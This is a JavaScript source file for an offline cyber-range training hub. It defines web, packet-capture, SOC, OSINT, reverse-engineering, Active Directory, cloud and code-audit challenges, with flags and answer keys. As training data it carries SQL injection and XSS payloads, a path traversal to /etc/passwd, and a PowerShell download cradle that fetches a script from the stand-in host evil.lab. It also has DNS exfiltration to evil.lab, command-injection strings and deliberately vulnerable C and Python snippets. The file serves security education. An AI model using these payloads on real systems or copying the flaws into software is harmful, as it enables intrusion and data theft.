/* BLACK STROKE v5 — CYBER RANGE HUB & 8 INTERACTIVE TRACKS (100% offline, zero eval) */
(function () {
  "use strict";

  var STORE_KEY = "bs_cyber_range_v1";

  function esc(s) {
    return String(s == null ? "" : s)
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;")
      .replace(/'/g, "&#39;");
  }

  function hexToAscii(hex) {
    var clean = String(hex || "").replace(/[^0-9a-fA-F]/g, "");
    var out = "";
    for (var i = 0; i + 1 < clean.length; i += 2) {
      var code = parseInt(clean.slice(i, i + 2), 16);
      out += (code >= 32 && code <= 126) ? String.fromCharCode(code) : ".";
    }
    return out;
  }

  function strToXorBytes(str, key) {
    var arr = [];
    for (var i = 0; i < str.length; i++) {
      var v = str.charCodeAt(i) ^ key;
      arr.push("0x" + ("0" + v.toString(16)).slice(-2));
    }
    return arr;
  }

  function psEncCmd(cmd) {
    var bin = "";
    for (var i = 0; i < cmd.length; i++) {
      var c = cmd.charCodeAt(i);
      bin += String.fromCharCode(c & 255, (c >> 8) & 255);
    }
    return btoa(bin);
  }

  function loadState() {
    try {
      var raw = localStorage.getItem(STORE_KEY);
      var parsed = raw ? JSON.parse(raw) : {};
      if (!parsed || typeof parsed !== "object") parsed = {};
      if (!parsed.solved) parsed.solved = {};
      if (!parsed.verified) parsed.verified = {};
      if (!parsed.progress) parsed.progress = {};
      return parsed;
    } catch (e) {
      return { solved: {}, verified: {}, progress: {} };
    }
  }

  function saveState() {
    try { localStorage.setItem(STORE_KEY, JSON.stringify(state)); } catch (e) {}
  }

  var state = loadState();
  var REV2_SECRET = "CYBER!";
  var REV2_ENC = strToXorBytes(REV2_SECRET, 0x2a);
  var SOC3_PS = "IEX (New-Object Net.WebClient).DownloadString('http://evil.lab/s.ps1')";
  var SOC3_B64 = psEncCmd(SOC3_PS);

  var TRACKS = [
    {
      id: "linux",
      tag: "SYS / OFFENSIVE",
      title: "Linux & Recon Labs",
      diff: "EASY–HARD",
      desc: "Inline bash-style terminal with real VFS, pipes, permissions, archives, hashing, SOC IR triage, VLAN 10.10.10.0/24, and Free Sandbox.",
      external: true,
      rooms: []
    },
    {
      id: "web",
      tag: "RED TEAM / OWASP",
      title: "Web Exploitation",
      diff: "EASY–MED",
      desc: "Simulated browser with URL bar, cookie inspector, and live HTTP/SQL views. Exploit SQLi, reflected XSS, IDOR, cookie roles, and path traversal.",
      rooms: [
        {
          id: "web1", short: "WEB 01: SQLi", title: "Web 01 — SQLi Login Bypass", diff: "EASY", xp: 150,
          flag: "BS{sql1_4uth_byp4ss_w1}",
          mode: "sqli",
          desc: "A legacy admin portal concatenates username straight into SQL without parameterization. Bypass authentication to log in as admin.",
          tasks: ["Submit a SQL injection payload in the Username field to make the WHERE clause always true."],
          hint: "Try: ' OR '1'='1  or  ' OR 1=1--  or  admin'--"
        },
        {
          id: "web2", short: "WEB 02: XSS", title: "Web 02 — Reflected XSS Probe", diff: "EASY", xp: 170,
          flag: "BS{r3fl3ct3d_xss_w2}",
          mode: "xss",
          desc: "The search bar reflects query parameter ?q= directly into the response page. Craft a payload that triggers script execution (safely sandboxed).",
          tasks: ["Submit a reflected XSS vector (script tag or inline event handler) into the search query."],
          hint: "Try: <script>alert(1)</script> or <img src=x onerror=alert(1)>"
        },
        {
          id: "web3", short: "WEB 03: IDOR", title: "Web 03 — IDOR Profile Leak", diff: "EASY", xp: 180,
          flag: "BS{1d0r_4dm1n_1d_w3}",
          mode: "idor",
          desc: "The HR portal loads employee profiles by numeric ?id= without checking who is logged in. Enumerate the hidden IT admin account.",
          tasks: ["Change the URL id parameter from 1001 to locate the administrator account provisioned just before 1001."],
          hint: "Edit the URL bar to: http://hr.bs/profile?id=1000"
        },
        {
          id: "web4", short: "WEB 04: COOKIE", title: "Web 04 — Cookie Role Tampering", diff: "MED", xp: 200,
          flag: "BS{c00k13_t4mp3r_w4}",
          mode: "cookie",
          desc: "The dashboard trusts a plain, unsigned client cookie to decide authorization. Inspect and tamper the role value to escalate access.",
          tasks: ["Modify the role cookie from guest to admin and send the request."],
          hint: "Set role=admin in the Cookie Inspector and click Send Request."
        },
        {
          id: "web5", short: "WEB 05: TRAVERSAL", title: "Web 05 — Robots & Path Traversal", diff: "MED", xp: 250,
          flag: "BS{p4th_tr4v_r0b0ts_w5}",
          mode: "traversal",
          desc: "Recon hidden paths on files.bs, then abuse the unvalidated ?file= download parameter to traverse out of the webroot.",
          tasks: [
            "Check http://files.bs/robots.txt for disallowed paths and hints.",
            "Request ../../etc/passwd via the /download?file= endpoint."
          ],
          hint: "First visit /robots.txt, then visit http://files.bs/download?file=../../etc/passwd"
        }
      ]
    },
    {
      id: "pcap",
      tag: "BLUE / NETWORK",
      title: "Network & PCAP Lab",
      diff: "EASY–MED",
      desc: "Wireshark-style packet table with live protocol filtering and hex/ASCII payload inspection. Catch cleartext creds, DNS exfil, SYN scans, and ICMP tunnels.",
      rooms: [
        {
          id: "pcap1", short: "PCAP 01: HTTP", title: "PCAP 01 — Cleartext HTTP Creds", diff: "EASY", xp: 160,
          flag: "BS{http_cl34rt3xt_p1}",
          desc: "Filter the capture for HTTP traffic, inspect the POST login frame, and recover the cleartext password transmitted without TLS.",
          hint: "Filter HTTP, click packet #3 (POST /login), and submit the pass= value.",
          packets: [
            { id: 1, time: "0.001", src: "10.10.10.14", dst: "10.10.10.5", proto: "TCP", len: 66, info: "51422 -> 80 [SYN]", detail: "Three-way handshake initiated." },
            { id: 2, time: "0.003", src: "10.10.10.5", dst: "10.10.10.14", proto: "TCP", len: 66, info: "80 -> 51422 [SYN, ACK]", detail: "Server port 80 open." },
            { id: 3, time: "0.015", src: "10.10.10.14", dst: "10.10.10.5", proto: "HTTP", len: 248, info: "POST /login HTTP/1.1", flagRow: true, detail: "Host: portal.lab\nContent-Type: application/x-www-form-urlencoded\n\nuser=svc_web&pass=Winter2026!" },
            { id: 4, time: "0.021", src: "10.10.10.5", dst: "10.10.10.14", proto: "HTTP", len: 142, info: "200 OK (session issued)", detail: "HTTP/1.1 200 OK\nSet-Cookie: sid=88af92; HttpOnly" },
            { id: 5, time: "0.109", src: "10.10.10.14", dst: "10.10.10.1", proto: "DNS", len: 74, info: "Standard query A cdn.lab", detail: "Normal DNS resolution -> 10.10.10.30" }
          ],
          questions: [{ key: "pw", label: "Recovered password from HTTP POST:", answer: ["winter2026!"], placeholder: "e.g. Password123" }]
        },
        {
          id: "pcap2", short: "PCAP 02: DNS", title: "PCAP 02 — DNS Exfiltration", diff: "MED", xp: 200,
          flag: "BS{dns_3xf1l_h3x_p2}",
          desc: "An insider host is smuggling data inside hex-encoded DNS subdomains. Filter DNS, decode the 3 chunks using the built-in Hex -> ASCII helper, and submit the secret.",
          hint: "Combine the 3 hex labels from evil.lab queries (4b45593a + 73686164 + 6f773432) and click Decode Hex.",
          hexHelper: true,
          packets: [
            { id: 1, time: "1.02", src: "10.10.10.22", dst: "10.10.10.1", proto: "DNS", len: 70, info: "Query A docs.bs.local", detail: "Normal internal lookup." },
            { id: 2, time: "1.44", src: "10.10.10.22", dst: "10.10.10.1", proto: "DNS", len: 92, info: "Query TXT 4b45593a.exfil.evil.lab", flagRow: true, hex: "4b45593a", detail: "Chunk 1/3 hex label: 4b45593a" },
            { id: 3, time: "1.55", src: "10.10.10.22", dst: "10.10.10.1", proto: "DNS", len: 92, info: "Query TXT 73686164.exfil.evil.lab", flagRow: true, hex: "73686164", detail: "Chunk 2/3 hex label: 73686164" },
            { id: 4, time: "1.61", src: "10.10.10.22", dst: "10.10.10.1", proto: "TCP", len: 54, info: "51880 -> 443 [ACK]", detail: "Keepalive." },
            { id: 5, time: "1.68", src: "10.10.10.22", dst: "10.10.10.1", proto: "DNS", len: 92, info: "Query TXT 6f773432.exfil.evil.lab", flagRow: true, hex: "6f773432", detail: "Chunk 3/3 hex label: 6f773432" }
          ],
          questions: [{ key: "sec", label: "Decoded exfiltrated text:", answer: ["key:shadow42", "shadow42"], placeholder: "e.g. KEY:..." }]
        },
        {
          id: "pcap3", short: "PCAP 03: SYN SCAN", title: "PCAP 03 — SYN Port-Scan Sweep", diff: "EASY", xp: 170,
          flag: "BS{syn_sc4n_8443_p3}",
          desc: "Identify the rogue scanner IP hitting 10.10.10.8 and find which single port responded with SYN, ACK (open).",
          hint: "Only port 8443 answers [SYN, ACK] instead of [RST, ACK].",
          packets: [
            { id: 1, time: "0.01", src: "192.168.1.77", dst: "10.10.10.8", proto: "TCP", len: 58, info: "44101 -> 21 [SYN]", flagRow: true, detail: "Probe port 21 (FTP)." },
            { id: 2, time: "0.02", src: "10.10.10.8", dst: "192.168.1.77", proto: "TCP", len: 54, info: "21 -> 44101 [RST, ACK]", detail: "Port 21 closed." },
            { id: 3, time: "0.03", src: "192.168.1.77", dst: "10.10.10.8", proto: "TCP", len: 58, info: "44102 -> 22 [SYN]", detail: "Probe port 22 (SSH)." },
            { id: 4, time: "0.04", src: "10.10.10.8", dst: "192.168.1.77", proto: "TCP", len: 54, info: "22 -> 44102 [RST, ACK]", detail: "Port 22 closed." },
            { id: 5, time: "0.05", src: "192.168.1.77", dst: "10.10.10.8", proto: "TCP", len: 58, info: "44103 -> 8443 [SYN]", flagRow: true, detail: "Probe port 8443." },
            { id: 6, time: "0.06", src: "10.10.10.8", dst: "192.168.1.77", proto: "TCP", len: 66, info: "8443 -> 44103 [SYN, ACK]", flagRow: true, detail: "OPEN PORT confirmed on TCP/8443!" }
          ],
          questions: [
            { key: "ip", label: "Scanner source IP:", answer: ["192.168.1.77"], placeholder: "e.g. 192.168.x.x" },
            { key: "port", label: "Open TCP port:", answer: ["8443"], placeholder: "e.g. 443" }
          ]
        },
        {
          id: "pcap4", short: "PCAP 04: ICMP", title: "PCAP 04 — ICMP Tunnel Payload", diff: "MED", xp: 210,
          flag: "BS{1cmp_tunn3l_p4}",
          desc: "ICMP ping packets normally carry alphabet filler. Inspect the oversized Echo Request to extract the covert tunnel token.",
          hint: "Filter ICMP and inspect packet #3 (148 bytes).",
          packets: [
            { id: 1, time: "2.00", src: "10.10.10.12", dst: "10.10.10.1", proto: "ICMP", len: 74, info: "Echo (ping) request seq=1", detail: "Payload: abcdefghijklmnopqrstuvwabcdefghi" },
            { id: 2, time: "2.01", src: "10.10.10.1", dst: "10.10.10.12", proto: "ICMP", len: 74, info: "Echo (ping) reply seq=1", detail: "Payload: abcdefghijklmnopqrstuvwabcdefghi" },
            { id: 3, time: "2.45", src: "10.10.10.12", dst: "198.51.100.7", proto: "ICMP", len: 148, info: "Echo (ping) request seq=2 [OVERSIZED]", flagRow: true, detail: "Type: 8 | Code: 0\nData: 0000  TUNNEL_TOKEN=icmp_ghost_9\nDestination is external!" },
            { id: 4, time: "2.99", src: "10.10.10.12", dst: "10.10.10.1", proto: "ICMP", len: 74, info: "Echo (ping) request seq=3", detail: "Normal filler." }
          ],
          questions: [{ key: "tok", label: "Value of TUNNEL_TOKEN:", answer: ["icmp_ghost_9"], placeholder: "e.g. token_value" }]
        }
      ]
    },
    {
      id: "soc",
      tag: "BLUE / SIEM",
      title: "SOC / SIEM Alert Triage",
      diff: "EASY–MED",
      desc: "Search raw logs, decode suspicious PowerShell commands, verify change tickets, and close alerts with True Positive / False Positive verdicts + IOCs.",
      rooms: [
        {
          id: "soc1", short: "SOC 01: BRUTE FORCE", title: "SOC 01 — SSH Brute-Force Alert", diff: "EASY", xp: 170,
          flag: "BS{s0c_brut3_tp_s1}",
          verdict: "TP",
          desc: "SIEM Rule #104 triggered on web-01 for high SSH failure rate. Filter the logs, decide True/False Positive, and enter the attacker IP.",
          hint: "ACCEPTED login followed by sudo cat /etc/shadow confirms compromise (True Positive) from 185.220.101.44.",
          events: [
            "02:14:01 web-01 sshd: FAILED user=root src=185.220.101.44",
            "02:14:03 web-01 sshd: FAILED user=admin src=185.220.101.44",
            "02:14:05 web-01 sshd: FAILED user=deploy src=185.220.101.44",
            "02:14:19 web-01 sshd: ACCEPTED user=deploy src=185.220.101.44",
            "02:14:44 web-01 sudo: user=deploy cmd=/bin/cat /etc/shadow"
          ],
          iocLabel: "Attacker source IP:",
          iocAns: ["185.220.101.44"],
          iocPh: "e.g. 185.x.x.x"
        },
        {
          id: "soc2", short: "SOC 02: PHISHING", title: "SOC 02 — Phishing Header Triage", diff: "EASY", xp: 180,
          flag: "BS{ph1sh_h34d3r_s2}",
          verdict: "TP",
          desc: "An employee reported an urgent payroll reset email. Audit SPF/DKIM/DMARC and Reply-To headers to classify the alert.",
          hint: "SPF=FAIL, DKIM=FAIL, DMARC=REJECT, and spoofed Reply-To domain c0mpany-login.xyz -> True Positive.",
          events: [
            "From: HR Payroll <hr@company.pk>",
            "Reply-To: verify@c0mpany-login.xyz",
            "Subject: URGENT - Update Direct Deposit Today",
            "Authentication-Results: spf=fail dkim=fail dmarc=reject",
            "Link: http://c0mpany-login.xyz/reset-payroll"
          ],
          iocLabel: "Spoofed Reply-To domain:",
          iocAns: ["c0mpany-login.xyz"],
          iocPh: "e.g. evil.xyz"
        },
        {
          id: "soc3", short: "SOC 03: POWERSHELL", title: "SOC 03 — Encoded PowerShell Exec", diff: "MED", xp: 220,
          flag: "BS{ps_3nc_tr14g3_s3}",
          verdict: "TP",
          desc: "EDR flagged a hidden PowerShell process with -EncodedCommand. Safely decode the Base64 blob before classifying the alert.",
          hint: "Click 'Decode -EncodedCommand', then classify True Positive and submit evil.lab.",
          b64Payload: SOC3_B64,
          b64Decoded: SOC3_PS,
          events: [
            "09:11:02 WKSTN-07 parent=winword.exe child=powershell.exe",
            "CMD: powershell.exe -NoP -W Hidden -EncodedCommand " + SOC3_B64,
            "NET: outbound HTTP request attempted on TCP/80"
          ],
          iocLabel: "C2 staging domain inside decoded script:",
          iocAns: ["evil.lab"],
          iocPh: "e.g. bad.domain"
        },
        {
          id: "soc4", short: "SOC 04: SCAN NOISE", title: "SOC 04 — Scheduled Vuln Scanner", diff: "EASY", xp: 190,
          flag: "BS{sc4n_fp_t1ck3t_s4}",
          verdict: "FP",
          desc: "IDS fired a critical port-sweep alert at 02:15 UTC. Always correlate alerts against change tickets before waking up on-call.",
          hint: "CHG-8841 authorizes Nessus scanning from 10.10.10.250 during 02:00-03:00 UTC -> False Positive.",
          events: [
            "02:15:00 IDS: High-rate SYN sweep src=10.10.10.250 dst=10.10.10.0/24",
            "02:15:03 HTTP: User-Agent: Nessus Enterprise Scanner 10.x",
            "CMDB: ticket=CHG-8841 status=APPROVED window=02:00-03:00_UTC owner=SecOps"
          ],
          iocLabel: "Authorizing change ticket ID:",
          iocAns: ["chg-8841"],
          iocPh: "e.g. CHG-0000"
        }
      ]
    },
    {
      id: "osint",
      tag: "INTEL / DFIR",
      title: "OSINT & Forensics",
      diff: "EASY–MED",
      desc: "Correlate mock social bios, leaked commits, EXIF metadata, and shuffled breach logs on a tabbed evidence board.",
      rooms: [
        {
          id: "osint1", short: "OSINT 01: PIVOT", title: "OSINT 01 — Handle Pivot & Leak", diff: "EASY", xp: 180,
          flag: "BS{0s1nt_p1v0t_01}",
          mode: "evidence",
          desc: "Follow a developer handle across three evidence tabs to find the commit hash and leaked key left behind in git history.",
          hint: "Check Git History Diff -> commit 8a3f1c leaked API_KEY=bs_live_7741a.",
          tabs: [
            { name: "Social Bio", body: "Handle: @k4r4ch1_dev\nBio: Full-stack builder. Migrating staging configs to codehub/portal-config.\nLocation: Karachi" },
            { name: "Repo Commits", body: "Repo: codehub/k4r4ch1_dev/portal-config\n  9c1d02  update README\n  8a3f1c  cleanup old staging secret\n  2b0e44  initial commit" },
            { name: "Commit 8a3f1c Diff", body: "--- a/.env.staging\n+++ b/.env.staging\n- API_KEY=bs_live_7741a\n+ API_KEY=REDACTED_USE_VAULT" }
          ],
          questions: [
            { key: "ch", label: "Commit hash containing leak:", answer: ["8a3f1c"], placeholder: "6-char hash" },
            { key: "ak", label: "Leaked API_KEY value:", answer: ["bs_live_7741a"], placeholder: "bs_live_..." }
          ]
        },
        {
          id: "osint2", short: "OSINT 02: EXIF", title: "OSINT 02 — EXIF Metadata Forensics", diff: "MED", xp: 200,
          flag: "BS{3x1f_m3t4_02}",
          mode: "evidence",
          desc: "A suspect claims a photo was shot unedited in Lahore on an iPhone. Inspect the raw EXIF dump to verify where it was actually taken and edited.",
          hint: "24.8607 N, 67.0011 E is Karachi, and Software lists GIMP 2.10.",
          tabs: [
            { name: "Claimed Story", body: "Subject statement:\n\"I took this photo in Lahore at 14:00 PKT straight from my iPhone without editing.\"" },
            { name: "EXIF Tags", body: "Make: Canon\nModel: EOS R6\nDateTimeOriginal: 2026:12:10 03:18:22\nSoftware: GIMP 2.10\nGPSLatitude: 24.8607 N\nGPSLongitude: 67.0011 E" },
            { name: "Coordinate Note", body: "Reference lookup:\n  31.5204 N, 74.3587 E = Lahore\n  24.8607 N, 67.0011 E = Karachi\n  33.6844 N, 73.0479 E = Islamabad" }
          ],
          questions: [
            { key: "city", label: "Actual city from GPS:", answer: ["karachi"], placeholder: "City name" },
            { key: "sw", label: "Editing software used:", answer: ["gimp", "gimp 2.10"], placeholder: "Software name" }
          ]
        },
        {
          id: "osint3", short: "OSINT 03: TIMELINE", title: "OSINT 03 — Breach Timeline Order", diff: "MED", xp: 210,
          flag: "BS{t1m3l1n3_bdca_03}",
          mode: "timeline",
          desc: "Reconstruct the exact chronological attack sequence by clicking the 4 artifacts from earliest timestamp to latest.",
          hint: "Order by clock time: 03:04 (B) -> 03:08 (D) -> 03:11 (C) -> 03:19 (A).",
          items: [
            { id: "A", text: "[03:19:40] Outbound archive exfil.zip uploaded to 198.51.100.9" },
            { id: "B", text: "[03:04:12] User clicks macro invoice link from phishing email" },
            { id: "C", text: "[03:11:05] Local backdoor account 'svc_tmp' added to sudo group" },
            { id: "D", text: "[03:08:27] Dropper binary written to /tmp/.update" }
          ],
          order: ["B", "D", "C", "A"]
        }
      ]
    },
    {
      id: "rev",
      tag: "RE / BINARY",
      title: "Reverse / Crackme Lite",
      diff: "EASY–MED",
      desc: "Read C pseudocode checks, test inputs in a live runner, decode a single-byte XOR loop, and visualize a classic stack buffer overwrite.",
      rooms: [
        {
          id: "rev1", short: "REV 01: PIN MATH", title: "Rev 01 — Hardcoded Checksum PIN", diff: "EASY", xp: 180,
          flag: "BS{r3v_p1n_1344_r1}",
          mode: "rev",
          desc: "Solve the arithmetic condition directly from the decompiled C function to print ACCESS GRANTED.",
          hint: "(4039 - 7) / 3 = 1344.",
          code: "int check_pin(int pin) {\n  if (pin * 3 + 7 == 4039) {\n    puts(\"ACCESS GRANTED\");\n    return 1;\n  }\n  puts(\"DENIED\");\n  return 0;\n}",
          placeholder: "Enter numeric PIN...",
          checkFn: function (v) { return v.trim() === "1344"; },
          failMsg: "Output: DENIED — solve pin * 3 + 7 = 4039."
        },
        {
          id: "rev2", short: "REV 02: XOR 0x2A", title: "Rev 02 — Single-Byte XOR Key Loop", diff: "MED", xp: 220,
          flag: "BS{x0r_2a_cr4ck_r2}",
          mode: "rev",
          xorHelper: true,
          desc: "XOR is its own inverse: XOR each byte in enc[] with 0x2A to recover the 6-character secret password (case-sensitive).",
          hint: "Paste enc[] bytes into the XOR 0x2A Decoder below to recover CYBER!.",
          code: "unsigned char enc[6] = { " + REV2_ENC.join(", ") + " };\nint check_key(const char *in) {\n  if (strlen(in) != 6) return 0;\n  for (int i = 0; i < 6; i++) {\n    if ((in[i] ^ 0x2A) != enc[i]) return 0;\n  }\n  return 1;\n}",
          placeholder: "Enter 6-char password...",
          checkFn: function (v) { return v.trim() === REV2_SECRET; },
          failMsg: "Output: WRONG KEY — XOR each hex byte with 0x2A."
        },
        {
          id: "rev3", short: "REV 03: OVERFLOW", title: "Rev 03 — Stack Buffer Overwrite", diff: "MED", xp: 240,
          flag: "BS{st4ck_0v3rfl0w_r3}",
          mode: "overflow",
          desc: "strcpy() copies input into pass[8] with zero bounds checking, sitting right next to int is_admin on the stack. Overflow pass[8] to flip is_admin non-zero.",
          hint: "Type 9 or more characters (e.g. AAAAAAAAA) and run ./crackme.",
          code: "void login(const char *input) {\n  char pass[8];\n  int is_admin = 0;\n  strcpy(pass, input); // BUG: unbounded copy!\n  if (is_admin != 0) {\n    puts(\"ADMIN SHELL UNLOCKED\");\n  }\n}",
          placeholder: "Type payload (try >8 chars)..."
        }
      ]
    },
    {
      id: "ad",
      tag: "RED & BLUE / AD",
      title: "AD Attack Paths",
      diff: "MED–HARD",
      desc: "Mini BloodHound node-and-edge graph. Trace GenericAll chains, spot Kerberoastable SPN accounts, and cut edges to protect Domain Admin.",
      rooms: [
        {
          id: "ad1", short: "AD 01: GENERICALL", title: "AD 01 — GenericAll Hijack Chain", diff: "MED", xp: 210,
          flag: "BS{4d_g3n3r1c4ll_a1}",
          mode: "ad_find",
          desc: "Click nodes and edges to inspect ACLs. Locate the service account compromised via GenericAll, then click the final Domain Controller target.",
          hint: "Click 'svc_backup' (targeted by GenericAll), then click 'DC01'.",
          nodes: [
            { id: "j.doe", x: 75, y: 120, lbl: "j.doe", kind: "USER", info: "Standard domain user. Member of HelpDesk." },
            { id: "HelpDesk", x: 215, y: 120, lbl: "HelpDesk", kind: "GROUP", info: "Holds GenericAll ACL over svc_backup (can reset password!)." },
            { id: "svc_backup", x: 375, y: 120, lbl: "svc_backup", kind: "SVC", info: "Service account with AdminTo privileges on DC01." },
            { id: "DC01", x: 525, y: 120, lbl: "DC01", kind: "DC", info: "Primary Domain Controller — Domain Admin crown jewel." },
            { id: "FileSrv", x: 295, y: 210, lbl: "FileSrv", kind: "HOST", info: "Decoy file share server (read-only access)." }
          ],
          edges: [
            { id: "e1", from: "j.doe", to: "HelpDesk", lbl: "MemberOf" },
            { id: "e2", from: "HelpDesk", to: "svc_backup", lbl: "GenericAll", crit: true },
            { id: "e3", from: "svc_backup", to: "DC01", lbl: "AdminTo", crit: true },
            { id: "e4", from: "j.doe", to: "FileSrv", lbl: "ReadOnly" }
          ],
          targetNodes: ["svc_backup", "DC01"]
        },
        {
          id: "ad2", short: "AD 02: KERBEROAST", title: "AD 02 — Kerberoastable SPN Hunt", diff: "MED", xp: 220,
          flag: "BS{k3rb3r04st_spn_a2}",
          mode: "ad_spn",
          desc: "Inspect accounts in the graph to find which service account has a registered SPN (Service Principal Name) with an old password, then click Request TGS.",
          hint: "Click svc_sql to confirm its MSSQLSvc SPN, then click Request TGS.",
          nodes: [
            { id: "alice", x: 85, y: 125, lbl: "alice", kind: "USER", info: "Low-priv domain user. Can request TGS tickets for any SPN." },
            { id: "svc_print", x: 270, y: 65, lbl: "svc_print", kind: "SVC", info: "SPN: NONE. Not Kerberoastable." },
            { id: "svc_sql", x: 270, y: 185, lbl: "svc_sql", kind: "SVC", info: "SPN: MSSQLSvc/db01.bs.local:1433 | PwdLastSet: 2021-04-02 | MemberOf: ServerAdmins" },
            { id: "DB01", x: 475, y: 185, lbl: "DB01", kind: "HOST", info: "Production SQL Server managed by svc_sql." }
          ],
          edges: [
            { id: "e1", from: "alice", to: "svc_print", lbl: "Query" },
            { id: "e2", from: "alice", to: "svc_sql", lbl: "ReqTGS", crit: true },
            { id: "e3", from: "svc_sql", to: "DB01", lbl: "AdminTo" }
          ],
          targetSpn: "svc_sql"
        },
        {
          id: "ad3", short: "AD 03: CUT PATH", title: "AD 03 — Break the Path (Blue Team)", diff: "HARD", xp: 240,
          flag: "BS{bl00dh0und_cut_a3}",
          mode: "ad_cut",
          desc: "A compromised guest VPN account can chain CanRDP -> HasSession -> Domain Admins. Click the ONE edge to revoke so guest_vpn can no longer reach DA without disrupting HR or sysadmins.",
          hint: "Click the 'CanRDP' edge between guest_vpn and WS-DEV, then click Revoke Edge.",
          nodes: [
            { id: "guest_vpn", x: 75, y: 95, lbl: "guest_vpn", kind: "USER", info: "External contractor VPN account (low trust)." },
            { id: "WS-DEV", x: 225, y: 95, lbl: "WS-DEV", kind: "HOST", info: "Developer jump box holding an active adm_ops session." },
            { id: "adm_ops", x: 375, y: 95, lbl: "adm_ops", kind: "USER", info: "Tier-0 admin account legitimately used by IT ops." },
            { id: "DA", x: 525, y: 95, lbl: "Domain Admins", kind: "DC", info: "Tier-0 crown jewel group." },
            { id: "hr_user", x: 150, y: 205, lbl: "hr_user", kind: "USER", info: "Legitimate HR staff." },
            { id: "WS-HR", x: 360, y: 205, lbl: "WS-HR", kind: "HOST", info: "Isolated HR desktop." }
          ],
          edges: [
            { id: "cut_me", from: "guest_vpn", to: "WS-DEV", lbl: "CanRDP", crit: true },
            { id: "keep1", from: "WS-DEV", to: "adm_ops", lbl: "HasSession" },
            { id: "keep2", from: "adm_ops", to: "DA", lbl: "MemberOf" },
            { id: "keep3", from: "hr_user", to: "WS-HR", lbl: "CanRDP" }
          ],
          targetEdge: "cut_me"
        }
      ]
    },
    {
      id: "cloud",
      tag: "CLOUD / IAM",
      title: "Cloud & IAM Misconfig",
      diff: "EASY–MED",
      desc: "Audit a simulated BS-Cloud console: lock down public storage buckets, fix wildcard IAM policies, and tighten exposed 0.0.0.0/0 SSH firewall rules.",
      rooms: [
        {
          id: "cloud1", short: "CLOUD 01: BUCKET", title: "Cloud 01 — Public Storage Bucket", diff: "EASY", xp: 190,
          flag: "BS{s3_buck3t_l0ck_c1}",
          mode: "bucket",
          desc: "One production backup bucket is exposing .env.bak and db_dump.sql to the internet. Find it and enable Block Public Access.",
          hint: "Leave bs-assets-cdn public, and toggle bs-prod-backups to BLOCK PUBLIC ACCESS."
        },
        {
          id: "cloud2", short: "CLOUD 02: IAM JSON", title: "Cloud 02 — Wildcard IAM Policy", diff: "MED", xp: 210,
          flag: "BS{14m_l34st_pr1v_c2}",
          mode: "iam",
          desc: "InternAppRole currently holds \"Action\": \"*\" and \"Resource\": \"*\". Choose the least-privilege replacement policy that only reads bs-app-static.",
          hint: "Select the policy allowing only s3:GetObject on arn:bs:s3:::bs-app-static/*."
        },
        {
          id: "cloud3", short: "CLOUD 03: FIREWALL", title: "Cloud 03 — Exposed SSH Rule", diff: "EASY", xp: 210,
          flag: "BS{sg_ssh_r3str1ct_c3}",
          mode: "sg",
          desc: "TCP port 22 (SSH) is open to 0.0.0.0/0. Restrict SSH access to the management VPN subnet 10.10.10.0/24 and save.",
          hint: "Change TCP 22 Source CIDR to 10.10.10.0/24 and click Save Rule."
        }
      ]
    },
    {
      id: "audit",
      tag: "APPSEC / CODE",
      title: "Secure Code Audit",
      diff: "EASY–MED",
      desc: "Read C/Python snippets, click the exact vulnerable line, and pick the secure remediation patch. Pairs directly with your COMPILER tab.",
      rooms: [
        {
          id: "audit1", short: "AUDIT 01: GETS()", title: "Audit 01 — C Buffer Overflow", diff: "EASY", xp: 180,
          flag: "BS{aud1t_fget5_s4f3_v1}",
          vulnLine: 4,
          correctOpt: 1,
          desc: "Click the line introducing a classic stack buffer overflow, then select the safe C replacement.",
          hint: "Line 4 uses gets(username), which never checks buffer length. Replace with fgets().",
          lines: [
            "#include <stdio.h>",
            "int main() {",
            "  char username[32];",
            "  gets(username);",
            "  printf(\"Hello %s\\n\", username);",
            "  return 0;",
            "}"
          ],
          patches: [
            "scanf(\"%s\", username);",
            "fgets(username, sizeof(username), stdin);",
            "strcpy(username, stdin);"
          ]
        },
        {
          id: "audit2", short: "AUDIT 02: PRINTF", title: "Audit 02 — Format String Bug", diff: "MED", xp: 200,
          flag: "BS{aud1t_fmt_str_v2}",
          vulnLine: 3,
          correctOpt: 0,
          desc: "Attackers supplying %x or %n can leak or corrupt stack memory. Click the vulnerable line and choose the proper fix.",
          hint: "Line 3 passes user input directly as the format string. Use printf(\"%s\", msg).",
          lines: [
            "void log_msg(const char *msg) {",
            "  puts(\"[LOG]\");",
            "  printf(msg);",
            "  puts(\"\");",
            "}"
          ],
          patches: [
            "printf(\"%s\", msg);",
            "sprintf(out, msg);",
            "fprintf(stdout, msg);"
          ]
        },
        {
          id: "audit3", short: "AUDIT 03: CMD INJ", title: "Audit 03 — OS Command Injection", diff: "MED", xp: 200,
          flag: "BS{aud1t_cmd_1nj_v3}",
          vulnLine: 4,
          correctOpt: 2,
          desc: "Passing unvalidated host strings to system() lets attackers append ; id or && whoami. Click the vulnerable call and select the safe remediation.",
          hint: "Line 4 runs system(cmd). Validate strict IP format and invoke execvp() without a shell.",
          lines: [
            "void ping_host(const char *host) {",
            "  char cmd[128];",
            "  snprintf(cmd, sizeof(cmd), \"ping -c 1 %s\", host);",
            "  system(cmd);",
            "}"
          ],
          patches: [
            "popen(cmd, \"r\");",
            "system(strcat(cmd, \" 2>&1\"));",
            "Validate strict IP allowlist and run execvp(\"ping\", argv) with no shell."
          ]
        },
        {
          id: "audit4", short: "AUDIT 04: SQLI", title: "Audit 04 — SQL Query Builder", diff: "EASY", xp: 210,
          flag: "BS{aud1t_p4r4m_sql_v4}",
          vulnLine: 2,
          correctOpt: 1,
          desc: "Spot the string-concatenated SQL query and lock it down with parameterized binding.",
          hint: "Line 2 builds SQL with + u +. Bind u as a parameter placeholder (?).",
          lines: [
            "def find_user(db, u):",
            "    q = \"SELECT * FROM users WHERE name='\" + u + \"'\"",
            "    return db.execute(q).fetchall()"
          ],
          patches: [
            "q = f\"SELECT * FROM users WHERE name='{u}'\"",
            "return db.execute(\"SELECT * FROM users WHERE name=?\", (u,)).fetchall()",
            "u = u.replace(\" \", \"\")"
          ]
        }
      ]
    }
  ];

  var hubEl = null;
  var viewEl = null;
  var curTrack = null;
  var curRoom = null;
  var uiTemp = {};

  function getTrack(id) {
    for (var i = 0; i < TRACKS.length; i++) if (TRACKS[i].id === id) return TRACKS[i];
    return null;
  }

  function readLinuxStats() {
    var root = document.getElementById("bs-labs-root");
    var rooms = 17, done = 0, xp = 0, maxXp = 2770;
